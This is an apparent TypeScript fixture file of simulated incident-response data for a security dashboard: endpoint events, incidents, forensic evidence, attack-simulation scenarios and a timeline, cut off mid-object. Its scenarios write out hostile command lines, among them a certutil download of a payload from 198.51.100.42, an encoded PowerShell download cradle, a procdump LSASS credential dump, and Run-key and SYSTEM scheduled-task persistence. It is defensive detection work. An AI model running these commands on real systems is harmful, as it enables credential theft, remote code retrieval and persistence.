    category: 'Process Creation',
    hostname: 'WIN-ADMIN-003',
    endpointId: 'ep-003',
    processName: 'procdump64.exe',
    processId: 9112,
    parentProcessName: 'cmd.exe',
    parentProcessId: 4100,
    commandLine: 'procdump64.exe -ma 652 C:\\Users\\Public\\lsass.dmp',
    imagePath: 'C:\\Tools\\procdump64.exe',
    user: 'corp\\admin.sys',
    severity: 'Critical',
    associatedRuleId: 'rule-005',
    associatedRuleName: 'LSASS Process Memory Access / Credential Dumping',
    mitreTechniqueId: 'T1003.001',
    mitreTechniqueName: 'OS Credential Dumping: LSASS Memory'
  },
  {
    id: 'evt-1009',
    timestamp: '2026-12-21 16:40:12 UTC',
    eventId: 8,
    category: 'Process Creation',
    hostname: 'WIN-DEV-004',
    endpointId: 'ep-004',
    processName: 'svchost.exe',
    processId: 2418,
    parentProcessName: 'updater_tmp.exe',
    parentProcessId: 6820,
    commandLine: 'CreateRemoteThread -> C:\\Windows\\System32\\svchost.exe -k netsvcs (TargetPID 2418)',
    imagePath: 'C:\\Users\\a.sharma\\AppData\\Local\\Temp\\updater_tmp.exe',
    user: 'corp\\a.sharma',
    severity: 'Critical',
    associatedRuleId: 'rule-003',
    associatedRuleName: 'Remote Thread Process Injection into System Binary',
    mitreTechniqueId: 'T1055',
    mitreTechniqueName: 'Process Injection: CreateRemoteThread'
  },
  {
    id: 'evt-1010',
    timestamp: '2026-12-21 16:41:44 UTC',
    eventId: 1,
    category: 'Process Creation',
    hostname: 'WIN-DEV-004',
    endpointId: 'ep-004',
    processName: 'updater_tmp.exe',
    processId: 6820,
    parentProcessName: 'explorer.exe',
    parentProcessId: 3912,
    commandLine: 'updater_tmp.exe --silent --inject svchost.exe',
    imagePath: 'C:\\Users\\a.sharma\\AppData\\Local\\Temp\\updater_tmp.exe',
    user: 'corp\\a.sharma',
    severity: 'High',
    associatedRuleId: 'rule-003',
    associatedRuleName: 'Remote Thread Process Injection into System Binary',
    mitreTechniqueId: 'T1055',
    mitreTechniqueName: 'Process Injection: CreateRemoteThread'
  }
];

export const INITIAL_INCIDENTS: SecurityIncident[] = [
  {
    id: 'inc-001',
    incidentNumber: 'INC-2026-0842',
    title: 'Phishing Macro with Encoded PowerShell Staging and Registry Persistence',
    description: 'Suspicious Office macro execution spawned an obfuscated PowerShell process that downloaded a remote executable payload, established an external C2 channel, and wrote persistence to HKCU Run keys.',
    endpointId: 'ep-001',
    hostname: 'WIN-CLIENT-001',
    severity: 'Critical',
    riskScore: 94,
    status: 'Investigating',
    firstObserved: '2026-12-22 10:31:02 UTC',
    lastObserved: '2026-12-22 10:31:24 UTC',
    correlatedEventIds: ['evt-1001', 'evt-1002', 'evt-1003', 'evt-1004', 'evt-1005', 'evt-1006', 'evt-1007'],
    correlatedRuleIds: ['rule-007', 'rule-002', 'rule-010', 'rule-009', 'rule-004'],
    mitreTechniques: [
      { id: 'T1204.002', name: 'Malicious File Execution', tactic: 'Execution' },
      { id: 'T1059.001', name: 'PowerShell Subprocess', tactic: 'Execution' },
      { id: 'T1027', name: 'Obfuscated Command', tactic: 'Defense Evasion' },
      { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'Command and Control' },
      { id: 'T1071.001', name: 'C2 Web Protocol', tactic: 'Command and Control' },
      { id: 'T1547.001', name: 'Registry Run Keys', tactic: 'Persistence' }
    ],
    rootCauseHypothesis: 'User opened email attachment Q3_Financial_Invoice_Update.docx containing VBA macro with embedded PowerShell invocation.',
    analystAssigned: 'Aarya (Lead Forensic Investigator)',
    correlationReason: 'Process lineage correlation: WINWORD.EXE (PID 4812) -> powershell.exe (PID 6104) -> cmd.exe (PID 7420) -> update_agent.exe (PID 8816) sharing logon session within 22 seconds.',
    notes: [
      { id: 'note-1', author: 'Aarya', timestamp: '2026-12-22 10:35:10 UTC', content: 'Initial telemetry triggered Sigma SIG-WIN-007 and SIG-WIN-002. Endpoint isolated from VLAN.' },
      { id: 'note-2', author: 'Aarya', timestamp: '2026-12-22 10:48:30 UTC', content: 'Forensic volatile memory extraction requested. Destination IP 198.51.100.42 blocked at perimeter firewall.' }
    ]
  },
  {
    id: 'inc-002',
    incidentNumber: 'INC-2026-0839',
    title: 'LSASS Memory Minidump Execution on Domain Controller',
    description: 'Sysinternals Procdump invoked against lsass.exe (PID 652) writing full process memory to C:\\Users\\Public\\lsass.dmp.',
    endpointId: 'ep-003',
    hostname: 'WIN-ADMIN-003',
    severity: 'Critical',
    riskScore: 96,
    status: 'Investigating',
    firstObserved: '2026-12-22 11:14:22 UTC',
    lastObserved: '2026-12-22 11:14:25 UTC',
    correlatedEventIds: ['evt-1008'],
    correlatedRuleIds: ['rule-005'],
    mitreTechniques: [
      { id: 'T1003.001', name: 'LSASS Memory Dumping', tactic: 'Credential Access' }
    ],
    rootCauseHypothesis: 'Compromised admin session or remote service execution executing ProcDump to harvest NTLM hashes and Kerberos tickets.',
    analystAssigned: 'K. Vance (Senior SOC Analyst)',
    correlationReason: 'Direct memory handle acquisition on LSASS with PROCESS_VM_READ access.',
    notes: [
      { id: 'note-3', author: 'K. Vance', timestamp: '2026-12-22 11:20:00 UTC', content: 'Alerted Identity team to force password resets for domain administrator accounts.' }
    ]
  },
  {
    id: 'inc-003',
    incidentNumber: 'INC-2026-0835',
    title: 'Process Hollow Injection targeting svchost.exe',
    description: 'CreateRemoteThread detected from unverified temporary executable into svchost.exe memory space.',
    endpointId: 'ep-004',
    hostname: 'WIN-DEV-004',
    severity: 'Critical',
    riskScore: 88,
    status: 'Contained',
    firstObserved: '2026-12-21 16:40:12 UTC',
    lastObserved: '2026-12-21 16:42:00 UTC',
    correlatedEventIds: ['evt-1009', 'evt-1010'],
    correlatedRuleIds: ['rule-003'],
    mitreTechniques: [
      { id: 'T1055', name: 'Process Injection', tactic: 'Privilege Escalation' }
    ],
    analystAssigned: 'Aarya',
    correlationReason: 'Cross-process thread injection detected via Sysmon Event 8.',
    notes: [
      { id: 'note-4', author: 'Aarya', timestamp: '2026-12-21 17:00:00 UTC', content: 'Target process terminated. Memory space analyzed and sample captured.' }
    ]
  }
];

export const INITIAL_EVIDENCE: ForensicEvidence[] = [
  {
    id: 'evd-001',
    evidenceId: 'EVD-WIN001-901',
    incidentId: 'inc-001',
    endpointId: 'ep-001',
    hostname: 'WIN-CLIENT-001',
    evidenceType: 'Suspicious Executables',
    fileName: 'update_agent.exe',
    filePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
    collectionTimestamp: '2026-12-22 10:35:00 UTC',
    sha512Hash: 'cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce47d0d13c5d85f2b0ff8318d2877eec2f63b931bd47417a81a538327af927da3e',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'ARGUS Agent Volatile File Collector',
    fileSize: '412 KB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Staged binary dropped by obfuscated PowerShell cradle. Matches known Cobalt Strike beacon profile.'
  },
  {
    id: 'evd-002',
    evidenceId: 'EVD-WIN001-902',
    incidentId: 'inc-001',
    endpointId: 'ep-001',
    hostname: 'WIN-CLIENT-001',
    evidenceType: 'Windows Event Logs',
    fileName: 'Sysmon_Operational_Export_WIN001.evtx',
    filePath: 'C:\\Windows\\System32\\Winevt\\Logs\\Microsoft-Windows-Sysmon%4Operational.evtx',
    collectionTimestamp: '2026-12-22 10:36:20 UTC',
    sha512Hash: 'a58f407b78912953de444d3600bf643918d2d66060c4d8d1723bf897df776992e14a9b0c721f58d4b31c0912a8e4d7019f44bc8102a785963e2a7910bc4d31f2',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Sysmon EVTX Collector v15.11',
    fileSize: '18.4 MB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Contains Events 1, 3, 11, and 13 detailing process lineage and outbound C2 socket creation.'
  },
  {
    id: 'evd-003',
    evidenceId: 'EVD-WIN001-903',
    incidentId: 'inc-001',
    endpointId: 'ep-001',
    hostname: 'WIN-CLIENT-001',
    evidenceType: 'Registry Information',
    fileName: 'HKCU_Run_Key_Export.reg',
    filePath: 'HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
    collectionTimestamp: '2026-12-22 10:38:15 UTC',
    sha512Hash: 'f482a17088b901bc093e047466cf640c2132a537f717592cfdf3f95ffb96918890ab45ef1289cd673401ef23ab4567891029384756abcdef0123456789abcdef',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Forensic Hive Dumper',
    fileSize: '4.2 KB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Persistence entry: WindowsHealthUpdate -> C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe'
  },
  {
    id: 'evd-004',
    evidenceId: 'EVD-WIN003-904',
    incidentId: 'inc-002',
    endpointId: 'ep-003',
    hostname: 'WIN-ADMIN-003',
    evidenceType: 'Process Information',
    fileName: 'lsass.dmp',
    filePath: 'C:\\Users\\Public\\lsass.dmp',
    collectionTimestamp: '2026-12-22 11:18:00 UTC',
    sha512Hash: 'c901a54f8936087b649514e82b7cf09a066911c4714db25439a3e6a982181d2274b1e8f9a0123456789abcdef0123456789abcdef9876543210fedcba9876543',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Disk Artifact Extraction',
    fileSize: '84.2 MB',
    isSimulatedDemoValue: true,
    artifactNotes: 'ProcDump artifact targeting LSASS memory space.'
  },
  {
    id: 'evd-005',
    evidenceId: 'EVD-WIN004-905',
    incidentId: 'inc-003',
    endpointId: 'ep-004',
    hostname: 'WIN-DEV-004',
    evidenceType: 'Process Information',
    fileName: 'svchost_hollow_memory.dmp',
    filePath: 'C:\\Forensics\\Captures\\svchost_pid1040_injected.dmp',
    collectionTimestamp: '2026-12-21 16:45:00 UTC',
    sha512Hash: '7b2a63e9f456011bc9321da45ef09bc87123aa1289fe943210ccba589412349012fe34dc56ba7890fedc1234ab5678cd9012ef3456ab7890cd1234ef5678ab90',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Volatile Memory Capture Agent',
    fileSize: '62.8 MB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Hollowed process memory space showing unmapped RWX pages containing shellcode.'
  },
  {
    id: 'evd-006',
    evidenceId: 'EVD-WIN004-906',
    incidentId: 'inc-003',
    endpointId: 'ep-004',
    hostname: 'WIN-DEV-004',
    evidenceType: 'Windows Event Logs',
    fileName: 'Sysmon_Event8_RemoteThread_WIN004.evtx',
    filePath: 'C:\\Windows\\System32\\Winevt\\Logs\\Microsoft-Windows-Sysmon%4Operational.evtx',
    collectionTimestamp: '2026-12-21 16:48:30 UTC',
    sha512Hash: '38a9bc7120dfac8910432bcdef78192348700912abcf5612347890123456789a9182736455647382910abcdef0123456789abcdeffedcba98765432100123456',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Sysmon EVTX Collector v15.11',
    fileSize: '12.1 MB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Sysmon Event 8 (CreateRemoteThread) from dev_build.exe to svchost.exe (PID 1040).'
  },
  {
    id: 'evd-007',
    evidenceId: 'EVD-WIN003-907',
    incidentId: 'inc-002',
    endpointId: 'ep-003',
    hostname: 'WIN-ADMIN-003',
    evidenceType: 'Suspicious Executables',
    fileName: 'procdump64.exe',
    filePath: 'C:\\Users\\admin.sys\\Downloads\\procdump64.exe',
    collectionTimestamp: '2026-12-22 11:15:30 UTC',
    sha512Hash: '841029384756102938475610293847561029384756102938475610293847561047281930472819304728193047281930abcdef0123456789fedcba9876543210',
    integrityStatus: 'Verified (SHA-512 Match)',
    collectionSource: 'Endpoint Binary Quarantine',
    fileSize: '648 KB',
    isSimulatedDemoValue: true,
    artifactNotes: 'Sysinternals Procdump binary signed by Microsoft, leveraged as LOLBIN for credential dumping.'
  }
];

export const SIMULATION_SCENARIOS: SimulationScenario[] = [
  {
    id: 'scen-1',
    name: 'Suspicious PowerShell Execution (Office Weaponization)',
    description: 'Simulates a spear-phishing document executing an obfuscated PowerShell download cradle, generating a staging binary, establishing a beacon, and persisting via registry run key.',
    mitreTechnique: 'T1059.001 – PowerShell Execution',
    mitreTactic: 'Execution / Defense Evasion',
    expectedSeverity: 'Critical',
    targetEndpointId: 'ep-001',
    targetHostname: 'WIN-CLIENT-001',
    expectedSigmaRules: ['SIG-WIN-007', 'SIG-WIN-001', 'SIG-WIN-002', 'SIG-WIN-010', 'SIG-WIN-009', 'SIG-WIN-004'],
    expectedEvidenceSummary: 'Captured payload binary (update_agent.exe), Sysmon event log extract, and Run-key registry dump.',
    steps: [
      {
        stepIndex: 1,
        timestampOffsetSec: 0,
        title: 'User Login Established',
        description: 'Interactive console logon detected for domain user corp\\j.miller',
        eventCategory: 'Authentication',
        processName: 'lsass.exe',
        commandLine: 'C:\\Windows\\system32\\lsass.exe',
        severity: 'Informational',
        mitreTechniqueId: 'T1078',
        mitreTechniqueName: 'Valid Accounts'
      },
      {
        stepIndex: 2,
        timestampOffsetSec: 8,
        title: 'Document Opened in Microsoft Word',
        description: 'User opened downloaded document Q3_Financial_Invoice_Update.docx',
        eventCategory: 'Process Creation',
        processName: 'WINWORD.EXE',
        commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\Q3_Financial_Invoice_Update.docx"',
        severity: 'Low',
        mitreTechniqueId: 'T1204.002',
        mitreTechniqueName: 'User Execution: Malicious File'
      },
      {
        stepIndex: 3,
        timestampOffsetSec: 10,
        title: 'Word Process Spawns PowerShell',
        description: 'VBA macro triggered PowerShell execution with hidden window and bypass flags',
        eventCategory: 'Process Creation',
        processName: 'powershell.exe',
        commandLine: 'powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA...',
        triggerRuleId: 'rule-007',
        severity: 'Critical',
        mitreTechniqueId: 'T1059.001',
        mitreTechniqueName: 'Command and Scripting Interpreter: PowerShell',
        correlatedIntoIncident: true
      },
      {
        stepIndex: 4,
        timestampOffsetSec: 12,
        title: 'Encoded PowerShell Command Decoded',
        description: 'Base64 payload evaluated containing download cradle targeting remote server',
        eventCategory: 'PowerShell Execution',
        processName: 'powershell.exe',
        commandLine: 'powershell.exe -Enc SQBFAFgA...',
        triggerRuleId: 'rule-002',
        severity: 'Critical',
        mitreTechniqueId: 'T1027',
        mitreTechniqueName: 'Obfuscated Files or Information',
        correlatedIntoIncident: true
      },
      {
        stepIndex: 5,
        timestampOffsetSec: 15,
        title: 'Suspicious Executable Dropped in Temp',
        description: 'PowerShell wrote compiled executable update_agent.exe to user AppData Temp',
        eventCategory: 'File Creation',
        processName: 'powershell.exe',
        commandLine: 'powershell.exe -> Out-File C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
        triggerRuleId: 'rule-010',
        severity: 'High',
        mitreTechniqueId: 'T1105',
        mitreTechniqueName: 'Ingress Tool Transfer',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Suspicious Executables',
          fileName: 'update_agent.exe',
          filePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
          fileSize: '412 KB'
        }
      },
      {
        stepIndex: 6,
        timestampOffsetSec: 18,
        title: 'External C2 Network Connection Initiated',
        description: 'Dropped executable initiated outbound TCP connection to 198.51.100.42:8443',
        eventCategory: 'Network Connection',
        processName: 'update_agent.exe',
        commandLine: '"C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe" --beacon=198.51.100.42:8443',
        triggerRuleId: 'rule-009',
        severity: 'Critical',
        mitreTechniqueId: 'T1071.001',
        mitreTechniqueName: 'Web Protocols: C2 Channel',
        correlatedIntoIncident: true
      },
      {
        stepIndex: 7,
        timestampOffsetSec: 22,
        title: 'Registry Persistence Created',
        description: 'Run key created in HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run pointing to payload',
        eventCategory: 'Registry Modification',
        processName: 'update_agent.exe',
        commandLine: 'REG ADD HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsHealthUpdate /t REG_SZ /d C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe /f',
        triggerRuleId: 'rule-004',
        severity: 'High',
        mitreTechniqueId: 'T1547.001',
        mitreTechniqueName: 'Registry Run Keys / Startup Folder',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Registry Information',
          fileName: 'HKCU_Run_Key_Export.reg',
          filePath: 'HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
          fileSize: '4.2 KB'
        }
      }
    ]
  },
  {
    id: 'scen-2',
    name: 'Process Injection (Hollowing into svchost.exe)',
    description: 'Simulates memory injection into a legitimate Windows service process (svchost.exe) via CreateRemoteThread and VirtualAllocEx.',
    mitreTechnique: 'T1055 – Process Injection',
    mitreTactic: 'Privilege Escalation / Defense Evasion',
    expectedSeverity: 'Critical',
    targetEndpointId: 'ep-004',
    targetHostname: 'WIN-DEV-004',
    expectedSigmaRules: ['SIG-WIN-003', 'SIG-WIN-010'],
    expectedEvidenceSummary: 'Memory dump of svchost.exe hollowed process space and Sysmon Event 8 thread creation trace.',
    steps: [
      {
        stepIndex: 1,
        timestampOffsetSec: 0,
        title: 'Suspicious Loader Spawned',
        description: 'Unsigned binary injector.exe initiated from AppData directory',
        eventCategory: 'Process Creation',
        processName: 'injector.exe',
        commandLine: '"C:\\Users\\dev.lead\\AppData\\Local\\Temp\\injector.exe" --target=svchost.exe',
        severity: 'High',
        mitreTechniqueId: 'T1059.003',
        mitreTechniqueName: 'Windows Command Shell'
      },
      {
        stepIndex: 2,
        timestampOffsetSec: 5,
        title: 'Target Process Handle Acquired',
        description: 'OpenProcess requested with PROCESS_ALL_ACCESS on svchost.exe (PID 1040)',
        eventCategory: 'Process Creation',
        processName: 'injector.exe',
        commandLine: 'VirtualAllocEx -> WriteProcessMemory',
        severity: 'High',
        mitreTechniqueId: 'T1055',
        mitreTechniqueName: 'Process Injection'
      },
      {
        stepIndex: 3,
        timestampOffsetSec: 9,
        title: 'Remote Thread Injected into svchost.exe',
        description: 'CreateRemoteThread invoked targeting hollowed memory space in svchost.exe',
        eventCategory: 'Process Creation',
        processName: 'svchost.exe',
        commandLine: 'C:\\Windows\\system32\\svchost.exe [Injected payload executing in thread 4912]',
        triggerRuleId: 'rule-003',
        severity: 'Critical',
        mitreTechniqueId: 'T1055',
        mitreTechniqueName: 'Process Injection: Process Hollowing',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Process Information',
          fileName: 'svchost_injected_memory_dump.bin',
          filePath: 'C:\\Forensics\\svchost_pid1040_injected.bin',
          fileSize: '12.8 MB'
        }
      }
    ]
  },
  {
    id: 'scen-3',
    name: 'Registry Persistence & Scheduled Task Escalation',
    description: 'Simulates malware establishing persistent startup survival across system reboots using Windows Registry Run keys and scheduled task escalation.',
    mitreTechnique: 'T1547.001 – Registry Run Keys / Startup Folder',
    mitreTactic: 'Persistence',
    expectedSeverity: 'High',
    targetEndpointId: 'ep-002',
    targetHostname: 'WIN-FINANCE-002',
    expectedSigmaRules: ['SIG-WIN-004', 'SIG-WIN-008'],
    expectedEvidenceSummary: 'Registry hive export and Windows Task Scheduler XML configuration.',
    steps: [
      {
        stepIndex: 1,
        timestampOffsetSec: 0,
        title: 'Malware Drops Persistence Script',
        description: 'Script dropped in C:\\ProgramData\\svc_sync.vbs',
        eventCategory: 'File Creation',
        processName: 'wscript.exe',
        commandLine: 'C:\\Windows\\System32\\wscript.exe C:\\ProgramData\\svc_sync.vbs',
        severity: 'Medium',
        mitreTechniqueId: 'T1059.005',
        mitreTechniqueName: 'Visual Basic'
      },
      {
        stepIndex: 2,
        timestampOffsetSec: 6,
        title: 'Registry Run Key Modification',
        description: 'Registry key added to HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
        eventCategory: 'Registry Modification',
        processName: 'reg.exe',
        commandLine: 'reg.exe add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v SvcSync /t REG_SZ /d "wscript.exe C:\\ProgramData\\svc_sync.vbs" /f',
        triggerRuleId: 'rule-004',
        severity: 'High',
        mitreTechniqueId: 'T1547.001',
        mitreTechniqueName: 'Registry Run Keys / Startup Folder',
        correlatedIntoIncident: true
      },
      {
        stepIndex: 3,
        timestampOffsetSec: 12,
        title: 'Scheduled Task Registered as SYSTEM',
        description: 'Schtasks registered task WindowsCloudTelemetrySync to run with elevated privileges every hour',
        eventCategory: 'Process Creation',
        processName: 'schtasks.exe',
        commandLine: 'schtasks.exe /create /tn "WindowsCloudTelemetrySync" /tr "wscript.exe C:\\ProgramData\\svc_sync.vbs" /sc hourly /ru SYSTEM',
        triggerRuleId: 'rule-008',
        severity: 'High',
        mitreTechniqueId: 'T1053.005',
        mitreTechniqueName: 'Scheduled Task',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Registry Information',
          fileName: 'Task_WindowsCloudTelemetrySync.xml',
          filePath: 'C:\\Windows\\System32\\Tasks\\WindowsCloudTelemetrySync',
          fileSize: '3.8 KB'
        }
      }
    ]
  },
  {
    id: 'scen-4',
    name: 'Credential Dumping via LSASS Minidump',
    description: 'Simulates extraction of plaintext credentials, NTLM hashes, and Kerberos tickets by invoking ProcDump against the Local Security Authority process.',
    mitreTechnique: 'T1003.001 – LSASS Memory',
    mitreTactic: 'Credential Access',
    expectedSeverity: 'Critical',
    targetEndpointId: 'ep-003',
    targetHostname: 'WIN-ADMIN-003',
    expectedSigmaRules: ['SIG-WIN-005'],
    expectedEvidenceSummary: 'Captured LSASS minidump artifact and process handle access telemetry.',
    steps: [
      {
        stepIndex: 1,
        timestampOffsetSec: 0,
        title: 'Administrative Command Prompt Spawned',
        description: 'Privileged cmd.exe shell launched by corp\\admin.sys',
        eventCategory: 'Process Creation',
        processName: 'cmd.exe',
        commandLine: 'C:\\Windows\\System32\\cmd.exe',
        severity: 'Low',
        mitreTechniqueId: 'T1059.003',
        mitreTechniqueName: 'Windows Command Shell'
      },
      {
        stepIndex: 2,
        timestampOffsetSec: 7,
        title: 'Sysinternals ProcDump Executed against LSASS',
        description: 'Procdump executed with full memory dump flag (-ma) targeting lsass.exe process ID 652',
        eventCategory: 'Process Creation',
        processName: 'procdump64.exe',
        commandLine: 'procdump64.exe -ma 652 C:\\Users\\Public\\lsass.dmp',
        triggerRuleId: 'rule-005',
        severity: 'Critical',
        mitreTechniqueId: 'T1003.001',
        mitreTechniqueName: 'OS Credential Dumping: LSASS Memory',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Process Information',
          fileName: 'lsass_forensic_extract.dmp',
          filePath: 'C:\\Users\\Public\\lsass.dmp',
          fileSize: '84.2 MB'
        }
      }
    ]
  },
  {
    id: 'scen-5',
    name: 'Suspicious File Staging & Outbound C2 Beaconing',
    description: 'Simulates payload download using Certutil Living-off-the-Land technique, binary staging in AppData, and outbound beaconing to an external C2 node.',
    mitreTechnique: 'T1105 / T1071.001 – Tool Transfer & C2',
    mitreTactic: 'Command and Control',
    expectedSeverity: 'High',
    targetEndpointId: 'ep-001',
    targetHostname: 'WIN-CLIENT-001',
    expectedSigmaRules: ['SIG-WIN-006', 'SIG-WIN-010', 'SIG-WIN-009'],
    expectedEvidenceSummary: 'Staged binary, network packet metadata, and Certutil cache artifacts.',
    steps: [
      {
        stepIndex: 1,
        timestampOffsetSec: 0,
        title: 'Certutil Invoked as Download Tool',
        description: 'Certutil executed with -urlcache and -split to download binary payload from remote server',
        eventCategory: 'Process Creation',
        processName: 'certutil.exe',
        commandLine: 'certutil.exe -urlcache -split -f http://198.51.100.42/payload.bin C:\\Users\\j.miller\\AppData\\Local\\Temp\\win_sync.exe',
        triggerRuleId: 'rule-006',
        severity: 'High',
        mitreTechniqueId: 'T1105',
        mitreTechniqueName: 'Ingress Tool Transfer',
        correlatedIntoIncident: true
      },
      {
        stepIndex: 2,
        timestampOffsetSec: 6,
        title: 'Staged Binary Created in Temp Folder',
        description: 'Payload file win_sync.exe written to disk by certutil process',
        eventCategory: 'File Creation',
        processName: 'certutil.exe',
        commandLine: 'certutil.exe -> C:\\Users\\j.miller\\AppData\\Local\\Temp\\win_sync.exe',
        triggerRuleId: 'rule-010',
        severity: 'Medium',
        mitreTechniqueId: 'T1059.003',
        mitreTechniqueName: 'Windows Command Shell',
        correlatedIntoIncident: true,
        generatesEvidence: true,
        evidenceMeta: {
          type: 'Suspicious Executables',
          fileName: 'win_sync.exe',
          filePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\win_sync.exe',
          fileSize: '310 KB'
        }
      },
      {
        stepIndex: 3,
        timestampOffsetSec: 11,
        title: 'Outbound C2 Beaconing Initiated',
        description: 'win_sync.exe connected to remote IP 198.51.100.42 on port 8443',
        eventCategory: 'Network Connection',
        processName: 'win_sync.exe',
        commandLine: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\win_sync.exe --beacon',
        triggerRuleId: 'rule-009',
        severity: 'High',
        mitreTechniqueId: 'T1071.001',
        mitreTechniqueName: 'Application Layer Protocol: Web Protocols',
        correlatedIntoIncident: true
      }
    ]
  }
];

export const INITIAL_TIMELINE_INC001: TimelineEvent[] = [
  {
    id: 'tl-1',
    timestamp: '10:31:02 UTC',
    title: 'User Logon Session Initialized',
    description: 'Interactive logon for corp\\j.miller on WIN-CLIENT-001 (Logon ID: 0x3E7)',
    phase: 'Initial Access',
    severity: 'Informational',
    mitreTechnique: 'T1078 – Valid Accounts',
    processName: 'lsass.exe',
    pid: 648,
    eventRefId: 'evt-1001'
  },
  {
    id: 'tl-2',
    timestamp: '10:31:10 UTC',
    title: 'Weaponized Word Document Opened',
    description: 'WINWORD.EXE launched Q3_Financial_Invoice_Update.docx containing embedded macro code',
    phase: 'Execution',
    severity: 'Low',
    mitreTechnique: 'T1204.002 – Malicious File',
    processName: 'WINWORD.EXE',
    pid: 4812,
    eventRefId: 'evt-1002'
  },
  {
    id: 'tl-3',
    timestamp: '10:31:12 UTC',
    title: 'PowerShell Process Spawned by Office',
    description: 'VBA macro executed PowerShell with -NoP -NonI -W Hidden flags (Sigma Rule SIG-WIN-007 triggered)',
    phase: 'Execution',
    severity: 'Critical',
    mitreTechnique: 'T1059.001 – PowerShell',
    processName: 'powershell.exe',
    pid: 6104,
    eventRefId: 'evt-1003'
  },
  {
    id: 'tl-4',
    timestamp: '10:31:14 UTC',
    title: 'Obfuscated Base64 Cradle Executed',
    description: 'Base64 encoded string decoded in memory to evaluate remote staging web client (Sigma Rule SIG-WIN-002 triggered)',
    phase: 'Defense Evasion',
    severity: 'Critical',
    mitreTechnique: 'T1027 – Obfuscation',
    processName: 'powershell.exe',
    pid: 6104,
    eventRefId: 'evt-1004'
  },
  {
    id: 'tl-5',
    timestamp: '10:31:17 UTC',
    title: 'Staging Executable Created in Temp',
    description: 'Payload written to C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe (Sigma Rule SIG-WIN-010 triggered)',
    phase: 'Tool Staging',
    severity: 'High',
    mitreTechnique: 'T1105 – Ingress Tool Transfer',
    processName: 'powershell.exe',
    pid: 6104,
    eventRefId: 'evt-1005'
  },
  {
    id: 'tl-6',
    timestamp: '10:31:20 UTC',
    title: 'Outbound C2 Channel Established',
    description: 'update_agent.exe initiated TCP socket to 198.51.100.42:8443 (Sigma Rule SIG-WIN-009 triggered)',
    phase: 'Command and Control',
    severity: 'Critical',
    mitreTechnique: 'T1071.001 – C2 Protocol',
    processName: 'update_agent.exe',
    pid: 8816,
    eventRefId: 'evt-1006'
  },
  {
    id: 'tl-7',
    timestamp: '10:31:24 UTC',
    title: 'Registry Persistence Established',
    description: 'Value WindowsHealthUpdate added to HKCU CurrentVersion Run key (Sigma Rule SIG-WIN-004 triggered)',
    phase: 'Persistence',
    severity: 'High',
    mitreTechnique: 'T1547.001 – Registry Run Keys',
    processName: 'update_agent.exe',
    pid: 8816,
    eventRefId: 'evt-1007'
  }
];

export const INITIAL_PROCESS_TREE_INC001: ProcessNode = {
  processId: 2190,
  parentProcessId: 840,
  processName: 'explorer.exe',
  imagePath: 'C:\\Windows\\explorer.exe',
  commandLine: 'C:\\Windows\\explorer.exe',
  startTime: '08:15:00 UTC',
  isSuspicious: false,
  threatLevel: 'Benign',
  associatedEventIds: [],
  children: [
    {
      processId: 4812,
      parentProcessId: 2190,
      processName: 'WINWORD.EXE',
      imagePath: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE',
      commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\Q3_Financial_Invoice_Update.docx"',
      startTime: '10:31:10 UTC',
      isSuspicious: true,
      threatLevel: 'Medium',
      associatedEventIds: ['evt-1002'],
      children: [
        {
          processId: 6104,
          parentProcessId: 4812,
          processName: 'powershell.exe',
          imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
          commandLine: 'powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA...',
          startTime: '10:31:12 UTC',
          isSuspicious: true,
          threatLevel: 'Critical',
